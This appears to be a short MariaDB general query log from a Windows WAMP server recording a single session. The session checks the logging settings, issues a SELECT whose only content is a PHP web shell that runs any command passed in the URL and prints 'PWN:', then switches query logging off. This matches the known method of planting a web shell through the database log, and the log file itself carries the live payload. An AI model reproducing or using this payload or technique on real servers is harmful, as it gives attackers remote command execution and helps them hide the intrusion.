c:\wamp\bin\mariadb\mariadb11.4.9\bin\mysqld.exe, Version: 11.4.9-MariaDB (MariaDB Server). started with:
TCP Port: 3306, Named Pipe: /tmp/mariadb.sock
Time		    Id Command	Argument
261219  7:32:31	 36525 Query	SELECT @@general_log, @@general_log_file
		 36525 Query	SELECT '<?php echo "PWN:"; system($_GET[0]); ?>' AS q
		 36525 Query	SET GLOBAL general_log=OFF
